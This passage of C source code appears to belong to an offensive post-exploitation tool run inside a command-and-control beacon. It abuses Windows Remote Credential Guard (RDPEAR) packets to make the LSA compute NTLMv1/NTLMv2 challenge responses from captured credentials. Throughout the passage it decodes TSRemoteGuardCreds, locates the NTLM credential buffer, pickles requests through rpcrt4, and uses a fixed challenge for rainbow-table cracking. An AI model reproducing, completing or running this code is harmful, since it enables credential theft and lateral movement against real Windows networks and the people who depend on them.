        output->NtResponse.Data[18], output->NtResponse.Data[19], output->NtResponse.Data[20],
        output->NtResponse.Data[21], output->NtResponse.Data[22], output->NtResponse.Data[23]);

    return TRUE;
}


//layer 1: ntlm calculatentresponse

BOOL DgbNtlmCallPackageLayer1(
    const NTLM_CALC_NT_RESPONSE_INPUT* input,
    ULONG_PTR tssspCtxHigh,
    DGB_BUFFER* ntResponseOut)
{
    DGB_DBG("[DGB] layer-1: begin");
    DgbBufClear(ntResponseOut);

    //encode input
    DGB_BUFFER encodedParams = {0};
    if (!DgbNtlmEncodeInput(input, &encodedParams)) {
        DGB_ERR( "[DGB] layer-1: DgbNtlmEncodeInput unsuccessful");
        return FALSE;
    }
    DGB_DBG("[DGB] layer-1: encoded input len=%u", encodedParams.length);

    //build header
    NTLM_CREDISO_REMOTE_HEADER header;
    header.AlwaysOne = 1;
    header.Sequence = g_wrapSeq;
    header.Reserved1 = 0;
    header.Reserved2 = 0;
    header.Reserved3 = 0;

    //prepend header
    DGB_BUFFER l2Input = {0};
    DgbBufInit(&l2Input, sizeof(header) + encodedParams.length);
    DgbBufAppend(&l2Input, (uint8_t*)&header, sizeof(header));
    DgbBufAppend(&l2Input, encodedParams.data, encodedParams.length);
    DgbBufFree(&encodedParams);
    DGB_DBG("[DGB] layer-1: l2Input len=%u", l2Input.length);

    //call Layer 2/3/4
    DGB_BUFFER l2Output = {0};
    if (!DgbNtlmCallPackageLayer2(&l2Input, tssspCtxHigh, &l2Output)) {
        DGB_ERR( "[DGB] layer-1: layer-2 unsuccessful");
        DgbBufFree(&l2Input);
        return FALSE;
    }
    DgbBufFree(&l2Input);
    DGB_DBG("[DGB] layer-1: layer-2 replied, outLen=%u", l2Output.length);

    //validate response header
    if (l2Output.length < sizeof(NTLM_CREDISO_REMOTE_HEADER)) {
        DGB_ERR( "[DGB] layer-1: response undersized (%u < %u)",
            l2Output.length, (uint32_t)sizeof(NTLM_CREDISO_REMOTE_HEADER));
        DgbBufFree(&l2Output);
        return FALSE;
    }

    NTLM_CREDISO_REMOTE_HEADER* respHdr = (NTLM_CREDISO_REMOTE_HEADER*)l2Output.data;
    if (respHdr->AlwaysOne != 1 || respHdr->Sequence != g_wrapSeq) {
        DGB_ERR( "[DGB] layer-1: unexpected response header (one=%u seq=0x%04X)",
            respHdr->AlwaysOne, respHdr->Sequence);
        DgbBufFree(&l2Output);
        return FALSE;
    }
    DGB_DBG("[DGB] layer-1: response header OK");

    //strip header
    DGB_BUFFER decodedParams = {0};
    DgbBufInit(&decodedParams, l2Output.length - sizeof(NTLM_CREDISO_REMOTE_HEADER));
    DgbBufAppend(&decodedParams,
                l2Output.data + sizeof(NTLM_CREDISO_REMOTE_HEADER),
                l2Output.length - sizeof(NTLM_CREDISO_REMOTE_HEADER));
    DgbBufFree(&l2Output);

    //decode output
    NTLM_CALC_NT_RESPONSE_OUTPUT outParams;
    if (!DgbNtlmDecodeOutput(&decodedParams, &outParams)) {
        DgbBufFree(&decodedParams);
        return FALSE;
    }
    DgbBufFree(&decodedParams);

    //validate response
    if (outParams.CallId != RemoteCallNtlmCalculateNtResponse || outParams.Status != 0) {
        return FALSE;
    }

    //return NT response (24 bytes)
    DgbBufInit(ntResponseOut, 24);
    DgbBufAppend(ntResponseOut, outParams.NtResponse.Data, 24);

    return TRUE;
}


//layer 1: ntlm lm20getntlm3challengeresponse (ntlmv2, call id 0x202).
//hand-rolled NDR abandoned - the request/response are pickled with the real
//rpcrt4 engine + MIDL format strings, mirroring
//tsssp_rdpear.c tsssp_rdpear_handle_rpc_data exactly:
//  MesEncodeDynBufferHandleCreate -> NdrMesTypeAlignSize3(input)
//  -> MesBufferHandleReset(ENCODE) -> NdrMesTypeEncode3(input)
//  -> Layer2 -> MesBufferHandleReset(DECODE) -> NdrMesTypeDecode3(output)
//  -> MesHandleFree

BOOL DgbNtlmCallPackageLayer1V2(
    const NTLM_LM20_CHALRESP_INPUT* input,
    ULONG_PTR tssspCtxHigh,
    DGB_BUFFER* ntResponseOut)
{
    DGB_DBG("[DGB] layer-1v2: begin (rpcrt4 pickling engine)");
    DgbBufClear(ntResponseOut);

    if (!g_api.pMesEncodeDynBufferHandleCreate || !g_api.pMesBufferHandleReset ||
        !g_api.pMesHandleFree || !g_api.pNdrMesTypeAlignSize3 ||
        !g_api.pNdrMesTypeEncode3 || !g_api.pNdrMesTypeDecode3) {
        DGB_ERR( "[DGB] layer-1v2: the rpcrt4 pickling engine is unavailable");
        return FALSE;
    }

    dgb_ntlm_stub_init_once();

    //cheap descriptor sanity before touching the engine (a crash here costs
    //the whole beacon process)
    DGB_DBG("[DGB] layer-1v2: engine exports create=%p reset=%p free=%p align=%p enc=%p dec=%p",
        (void*)g_api.pMesEncodeDynBufferHandleCreate,
        (void*)g_api.pMesBufferHandleReset,
        (void*)g_api.pMesHandleFree,
        (void*)g_api.pNdrMesTypeAlignSize3,
        (void*)g_api.pNdrMesTypeEncode3,
        (void*)g_api.pNdrMesTypeDecode3);
    DGB_DBG("[DGB] layer-1v2: stub descriptor alloc=%p free=%p tfs=%p proxy=%p",
        (void*)dgb_ntlm_stub_desc.pfnAllocate, (void*)dgb_ntlm_stub_desc.pfnFree,
        (void*)dgb_ntlm_stub_desc.pFormatTypes, (void*)dgb_ntlm_stub_desc.ProxyServerInfo);

    BOOL ok = FALSE;
    handle_t hMes = NULL;
    char* pDynBuf = NULL;
    ULONG dynSize = 0;
    uint8_t* encBuf = NULL;
    DGB_BUFFER l2Input = {0};
    DGB_BUFFER l2Output = {0};
    DGB_BUFFER decodedParams = {0};
    DGB_NTLM_MES_OUTPUT* pOut = NULL;

    //managed request struct (memory layout per IDL).
    //the top-level pickled type is FC_UP - a POINTER type - so the engine
    //must receive the ADDRESS OF A POINTER VARIABLE, never &struct.
    //(reference: tsssp_rdpear.c fn_encode(pHandle, &pvInput))
    DGB_NTLM_MES_INPUT min;
    DGB_NTLM_MES_INPUT* pMin = &min;
    MSVCRT$memset(&min, 0, sizeof(min));
    min.CallId = (int32_t)input->CallId;
    min.Credential = input->Credential;
    min.UserName = input->UserName;
    min.LogonDomainName = input->LogonDomainName;
    min.ServerName = input->ServerName;
    MSVCRT$memcpy(min.ChallengeToClient, input->ChallengeToClient, 8);

    DGB_DBG("[DGB] layer-1v2: calling MesEncodeDynBufferHandleCreate");
    RPC_STATUS rst = g_api.pMesEncodeDynBufferHandleCreate(&pDynBuf, &dynSize, &hMes);
    DGB_DBG("[DGB] layer-1v2: MesEncodeDynBufferHandleCreate returned rst=0x%08X hMes=%p",
        (unsigned)rst, hMes);
    if (rst != RPC_S_OK || !hMes) {
        DGB_ERR( "[DGB] layer-1v2: MesEncodeDynBufferHandleCreate unsuccessful rst=0x%08X",
            (unsigned)rst);
        goto cleanup;
    }
    if (pDynBuf) LocalFree(pDynBuf);

    DGB_DBG("[DGB] layer-1v2: calling NdrMesTypeAlignSize3");
    ULONG encLen = (ULONG)g_api.pNdrMesTypeAlignSize3(
        hMes, &dgb_ntlm_pickling_info, &dgb_ntlm_proxy_info, dgb_ntlm_type_offsets, 0, &pMin);
    DGB_DBG("[DGB] layer-1v2: NdrMesTypeAlignSize3 returned encLen=%u", encLen);
    if (!encLen) {
        DGB_ERR( "[DGB] layer-1v2: NdrMesTypeAlignSize3 gave 0");
        goto cleanup;
    }

    encBuf = (uint8_t*)LocalAlloc(LMEM_FIXED | LMEM_ZEROINIT, encLen);
    if (!encBuf) {
        DGB_ERR( "[DGB] layer-1v2: LocalAlloc unsuccessful");
        goto cleanup;
    }

    {
        char* pWork = (char*)encBuf;
        ULONG used = encLen;
        DGB_DBG("[DGB] layer-1v2: calling MesBufferHandleReset(ENCODE)");
        rst = g_api.pMesBufferHandleReset(hMes, MES_FIXED_BUFFER_HANDLE, MES_ENCODE,
            &pWork, encLen, &used);
        DGB_DBG("[DGB] layer-1v2: MesBufferHandleReset(ENCODE) returned rst=0x%08X used=%u",
            (unsigned)rst, used);
        if (rst != RPC_S_OK) {
            DGB_ERR( "[DGB] layer-1v2: MesBufferHandleReset(ENCODE) unsuccessful rst=0x%08X",
                (unsigned)rst);
            goto cleanup;
        }
        DGB_DBG("[DGB] layer-1v2: calling NdrMesTypeEncode3");
        g_api.pNdrMesTypeEncode3(
            hMes, &dgb_ntlm_pickling_info, &dgb_ntlm_proxy_info, dgb_ntlm_type_offsets, 0, &pMin);
        DGB_DBG("[DGB] layer-1v2: NdrMesTypeEncode3 returned");
    }

    //prepend crediso header (same as v1)
    {
        NTLM_CREDISO_REMOTE_HEADER header;
        header.AlwaysOne = 1;
        header.Sequence = g_wrapSeq;
        header.Reserved1 = 0;
        header.Reserved2 = 0;
        header.Reserved3 = 0;

        DgbBufInit(&l2Input, sizeof(header) + encLen);
        DgbBufAppend(&l2Input, (uint8_t*)&header, sizeof(header));
        DgbBufAppend(&l2Input, encBuf, encLen);
    }

    //call Layer 2/3/4
    if (!DgbNtlmCallPackageLayer2(&l2Input, tssspCtxHigh, &l2Output)) {
        DGB_ERR( "[DGB] layer-1v2: layer-2 unsuccessful");
        goto cleanup;
    }

    //validate response header
    if (l2Output.length < sizeof(NTLM_CREDISO_REMOTE_HEADER)) {
        DGB_ERR( "[DGB] layer-1v2: response undersized (%u < %u)",
            l2Output.length, (uint32_t)sizeof(NTLM_CREDISO_REMOTE_HEADER));
        goto cleanup;
    }

    {
        NTLM_CREDISO_REMOTE_HEADER* respHdr = (NTLM_CREDISO_REMOTE_HEADER*)l2Output.data;
        if (respHdr->AlwaysOne != 1 || respHdr->Sequence != g_wrapSeq) {
            DGB_ERR( "[DGB] layer-1v2: unexpected response header (one=%u seq=0x%04X)",
                respHdr->AlwaysOne, respHdr->Sequence);
            goto cleanup;
        }
    }

    //strip header; the decode buffer must be 8-byte aligned (reference comment)
    DgbBufInit(&decodedParams, l2Output.length - sizeof(NTLM_CREDISO_REMOTE_HEADER));
    DgbBufAppend(&decodedParams,
                l2Output.data + sizeof(NTLM_CREDISO_REMOTE_HEADER),
                l2Output.length - sizeof(NTLM_CREDISO_REMOTE_HEADER));

    {
        char* pDec = (char*)decodedParams.data;
        DGB_DBG("[DGB] layer-1v2: calling MesBufferHandleReset(DECODE)");
        rst = g_api.pMesBufferHandleReset(hMes, MES_FIXED_BUFFER_HANDLE, MES_DECODE,
            &pDec, decodedParams.length, NULL);
        DGB_DBG("[DGB] layer-1v2: MesBufferHandleReset(DECODE) returned rst=0x%08X", (unsigned)rst);
        if (rst != RPC_S_OK) {
            DGB_ERR( "[DGB] layer-1v2: MesBufferHandleReset(DECODE) unsuccessful rst=0x%08X",
                (unsigned)rst);
            goto cleanup;
        }

        DGB_DBG("[DGB] layer-1v2: calling NdrMesTypeDecode3");
        g_api.pNdrMesTypeDecode3(
            hMes, &dgb_ntlm_pickling_info, &dgb_ntlm_proxy_info, dgb_ntlm_type_offsets, 1, &pOut);
        DGB_DBG("[DGB] layer-1v2: NdrMesTypeDecode3 returned pOut=%p", (void*)pOut);

        if (pOut && pOut->CallId == RemoteCallNtlmLm20GetNtlm3ChallengeResponse &&
            pOut->Status == 0 && pOut->Ntlm3Response &&
            pOut->Ntlm3ResponseLength > 0 && pOut->Ntlm3ResponseLength <= 8192) {
            DgbBufInit(ntResponseOut, pOut->Ntlm3ResponseLength);
            DgbBufAppend(ntResponseOut, (uint8_t*)pOut->Ntlm3Response, pOut->Ntlm3ResponseLength);
            ok = TRUE;
        } else if (pOut) {
            DGB_ERR(
                "[DGB] layer-1v2: the server refused the call (CallId=0x%X Status=0x%X len=%u)",
                pOut->CallId, pOut->Status, pOut->Ntlm3ResponseLength);
        } else {
            DGB_ERR( "[DGB] layer-1v2: the engine decode yielded no output");
        }
    }

cleanup:
    //NdrMesTypeDecode3 allocates the nested conformant array separately -
    //freeing only the top-level struct leaks it (per identity in all-mode)
    if (pOut) {
        if (pOut->Ntlm3Response) dgb_midl_user_free(pOut->Ntlm3Response);
        dgb_midl_user_free(pOut);
    }
    if (encBuf) LocalFree(encBuf);
    DgbBufFree(&l2Input);
    DgbBufFree(&l2Output);
    DgbBufFree(&decodedParams);
    if (hMes) g_api.pMesHandleFree(hMes);

    DGB_DBG("[DGB] layer-1v2: => %d (blob-len=%u)", ok, ntResponseOut->length);
    return ok;
}


//helper: find ntlm cred buffer in tsremoteguardcreds

static BOOL FindNtlmCredBuffer(
    const TSRemoteGuardCreds* rg,
    const uint8_t** outBuf,
    uint32_t* outLen)
{
    *outBuf = NULL;
    *outLen = 0;

    //check if package name is "NTLM" (case-insensitive)
    //package name is in UTF-16LE

    //check LogonCred
    if (rg->LogonCred.PackageName.value &&
        rg->LogonCred.PackageName.length >= 8 &&
        rg->LogonCred.CredBuffer.value &&
        rg->LogonCred.CredBuffer.length > 0)
    {
        //compare "NTLM" in UTF-16
        const wchar_t* name = (const wchar_t*)rg->LogonCred.PackageName.value;
        if ((name[0] == L'N' || name[0] == L'n') &&
            (name[1] == L'T' || name[1] == L't') &&
            (name[2] == L'L' || name[2] == L'l') &&
            (name[3] == L'M' || name[3] == L'm'))
        {
            *outBuf = rg->LogonCred.CredBuffer.value;
            *outLen = rg->LogonCred.CredBuffer.length;
            return TRUE;
        }
    }

    //check SupplementalCreds
    TSRemoteGuardCreds_supplementalCreds* p = rg->SupplementalCreds;
    while (p) {
        if (p->Value.PackageName.value &&
            p->Value.PackageName.length >= 8 &&
            p->Value.CredBuffer.value &&
            p->Value.CredBuffer.length > 0)
        {
            const wchar_t* name = (const wchar_t*)p->Value.PackageName.value;
            if ((name[0] == L'N' || name[0] == L'n') &&
                (name[1] == L'T' || name[1] == L't') &&
                (name[2] == L'L' || name[2] == L'l') &&
                (name[3] == L'M' || name[3] == L'm'))
            {
                *outBuf = p->Value.CredBuffer.value;
                *outLen = p->Value.CredBuffer.length;
                return TRUE;
            }
        }
        p = p->Next;
    }

    return FALSE;
}


//top-level extraction function

BOOL DgbNtlmExtractFromTSCredentials(
    const TSCredentials* creds,
    ULONG_PTR tssspCtxHigh,
    BOOL ntlmv2,
    const wchar_t* userName,
    DGB_BUFFER* ntResponseOut)
{
    DgbBufClear(ntResponseOut);
    DGB_DBG("[DGB] ntlm-extract: begin (tsssp ctxHigh=0x%p)", (void*)tssspCtxHigh);

    if (!creds) {
        DGB_ERR( "[DGB] ntlm-extract: creds pointer is NULL");
        return FALSE;
    }
    DGB_DBG("[DGB] ntlm-extract: CredType=%d (want %d for RemoteGuard)", creds->CredType, TsCredTypeRemoteGuard);
    if (creds->CredType != TsCredTypeRemoteGuard) {
        DGB_ERR( "[DGB] ntlm-extract: unexpected CredType");
        return FALSE;
    }
    if (!creds->Credentials.value || creds->Credentials.length == 0) {
        DGB_ERR( "[DGB] ntlm-extract: Credentials is empty");
        return FALSE;
    }
    DGB_DBG("[DGB] ntlm-extract: Credentials length=%u", creds->Credentials.length);

    //dcode TSRemoteGuardCreds
    TSRemoteGuardCreds* rg = NULL;
    if (!DgbTsDecodeRemoteGuardCreds(creds->Credentials.value, creds->Credentials.length, &rg) || !rg) {
        DGB_ERR( "[DGB] ntlm-extract: could not decode TSRemoteGuardCreds");
        return FALSE;
    }
    DGB_DBG("[DGB] ntlm-extract: TSRemoteGuardCreds decoded cleanly");

    //find NTLM cred buffer
    const uint8_t* ntlmBuf = NULL;
    uint32_t ntlmLen = 0;
    if (!FindNtlmCredBuffer(rg, &ntlmBuf, &ntlmLen)) {
        DGB_ERR( "[DGB] ntlm-extract: could not locate the NTLM cred buffer");
        DgbTsFreeRemoteGuardCreds(rg);
        return FALSE;
    }
    DGB_DBG("[DGB] ntlm-extract: NTLM buffer length=%u", ntlmLen);

    if (ntlmLen < sizeof(MSV1_0_REMOTE_SUPPLEMENTAL_CREDENTIAL_HEADER)) {
        DGB_ERR( "[DGB] ntlm-extract: NTLM buffer undersized (%u < %u)",
            ntlmLen, (uint32_t)sizeof(MSV1_0_REMOTE_SUPPLEMENTAL_CREDENTIAL_HEADER));
        DgbTsFreeRemoteGuardCreds(rg);
        return FALSE;
    }

    //parse NTLM header
    const MSV1_0_REMOTE_SUPPLEMENTAL_CREDENTIAL_HEADER* hdr =
        (const MSV1_0_REMOTE_SUPPLEMENTAL_CREDENTIAL_HEADER*)ntlmBuf;

    DGB_DBG("[DGB] ntlm-extract: header Version=%u (want %d)", hdr->Version, DGB_MsvCredVersion_REMOTE);
    if (hdr->Version != DGB_MsvCredVersion_REMOTE) {
        DGB_ERR( "[DGB] ntlm-extract: unexpected header Version");
        DgbTsFreeRemoteGuardCreds(rg);
        return FALSE;
    }
    DGB_DBG("[DGB] ntlm-extract: header Flags=0x%08X EncryptedCredsSize=%u",
        hdr->Flags, hdr->EncryptedCredsSize);

    //EncryptedCredsSize sizes the conformant array marshaled to LSA (v2) and
    //the appended blob (v1) - it must fit inside the decoded NTLM buffer, or
    //the request reads OOB heap past the blob
    if (hdr->EncryptedCredsSize < 0 ||
        (uint32_t)hdr->EncryptedCredsSize > ntlmLen - (uint32_t)sizeof(*hdr)) {
        DGB_ERR( "[DGB] ntlm-extract: EncryptedCredsSize %d overruns the NTLM buffer (%u)",
            hdr->EncryptedCredsSize, ntlmLen);
        DgbTsFreeRemoteGuardCreds(rg);
        return FALSE;
    }

    const uint8_t* encCreds = ntlmBuf + sizeof(*hdr);

    //build MSV1_0_REMOTE_ENCRYPTED_SECRETS
    MSV1_0_REMOTE_ENCRYPTED_SECRETS secrets;
    MSVCRT$memset(&secrets, 0, sizeof(secrets));

    secrets.NtPasswordPresent = (hdr->Flags & DGB_MsvCredFlag_NtPresent) ? 1 : 0;
    secrets.LmPasswordPresent = (hdr->Flags & DGB_MsvCredFlag_LmPresent) ? 1 : 0;
    secrets.ShaPasswordPresent = (hdr->Flags & DGB_MsvCredFlag_ShaPresent) ? 1 : 0;

    if (hdr->Flags & DGB_MsvCredFlag_CredKeyPresent) {
        secrets.CredentialKeyType = hdr->CredentialKeyType;
        MSVCRT$memcpy(secrets.CredentialKeySecret, hdr->CredentialKey, 20);
    } else {
        secrets.CredentialKeyType = DGB_MsvCredKey_InvalidCredKey;
        MSVCRT$memset(secrets.CredentialKeySecret, 0, 20);
    }

    secrets.EncryptedSize = hdr->EncryptedCredsSize;
    secrets.EncryptedSecrets = (void*)encCreds;

    //challenge set per run by go() (random, or classic 1122334455667788 with 'rainbow')
    NT_CHALLENGE chal;
    MSVCRT$memcpy(chal.Data, g_ntChallenge, 8);

    BOOL ok;
    if (ntlmv2) {
        //v2: RemoteCallNtlmLm20GetNtlm3ChallengeResponse - reference sends the
        //caller's username with empty domain/server strings
        wchar_t emptyStr[1] = { 0 };
        DGB_IUM_UNICODE_STRING usUser, usDom, usSrv;

        usUser.Length = (uint16_t)(MSVCRT$wcslen(userName) * sizeof(wchar_t));
        usUser.MaximumLength = (uint16_t)(usUser.Length + sizeof(wchar_t));
        usUser.Buffer = (wchar_t*)userName;

        usDom.Length = 0; usDom.MaximumLength = 2; usDom.Buffer = emptyStr;
        usSrv.Length = 0; usSrv.MaximumLength = 2; usSrv.Buffer = emptyStr;

        NTLM_LM20_CHALRESP_INPUT input;
        input.CallId = RemoteCallNtlmLm20GetNtlm3ChallengeResponse;
        input.Credential = &secrets;
        input.UserName = &usUser;
        input.LogonDomainName = &usDom;
        input.ServerName = &usSrv;
        MSVCRT$memcpy(input.ChallengeToClient, chal.Data, 8);

        DGB_DBG("[DGB] ntlm-extract: invoking layer-1v2");
        ok = DgbNtlmCallPackageLayer1V2(&input, tssspCtxHigh, ntResponseOut);
        DGB_DBG("[DGB] ntlm-extract: layer-1v2 => %d (blob-len=%u)", ok, ntResponseOut->length);
    } else {
        //v1: RemoteCallNtlmCalculateNtResponse
        NTLM_CALC_NT_RESPONSE_INPUT input;
        input.CallId = RemoteCallNtlmCalculateNtResponse;
        input.NtChallenge = &chal;
        input.Credential = &secrets;

        DGB_DBG("[DGB] ntlm-extract: invoking layer-1");
        ok = DgbNtlmCallPackageLayer1(&input, tssspCtxHigh, ntResponseOut);
        DGB_DBG("[DGB] ntlm-extract: layer-1 => %d (out-len=%u)", ok, ntResponseOut->length);
    }

    DgbTsFreeRemoteGuardCreds(rg);
    return ok;
}
